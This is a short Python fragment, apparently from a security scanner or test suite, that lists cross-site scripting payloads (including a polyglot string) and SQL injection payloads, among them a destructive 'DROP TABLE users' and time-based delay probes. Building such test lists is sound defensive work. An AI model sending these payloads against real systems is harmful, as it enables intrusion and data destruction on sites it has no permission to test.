XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg onload=alert('XSS')>",
    "javascript:alert('XSS')",
    "'><script>alert('XSS')</script>",
    "<iframe src=javascript:alert('XSS')>",
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
]

SQLI_PAYLOADS = [
    "' OR 1=1 --",
    "1' OR '1'='1",
    "' UNION SELECT NULL--",
    "'; DROP TABLE users--",
    "' OR SLEEP(5)--",
    "1; WAITFOR DELAY '0:0:5'--",
    "' AND (SELECT COUNT(*) FROM sysobjects)>0--",
]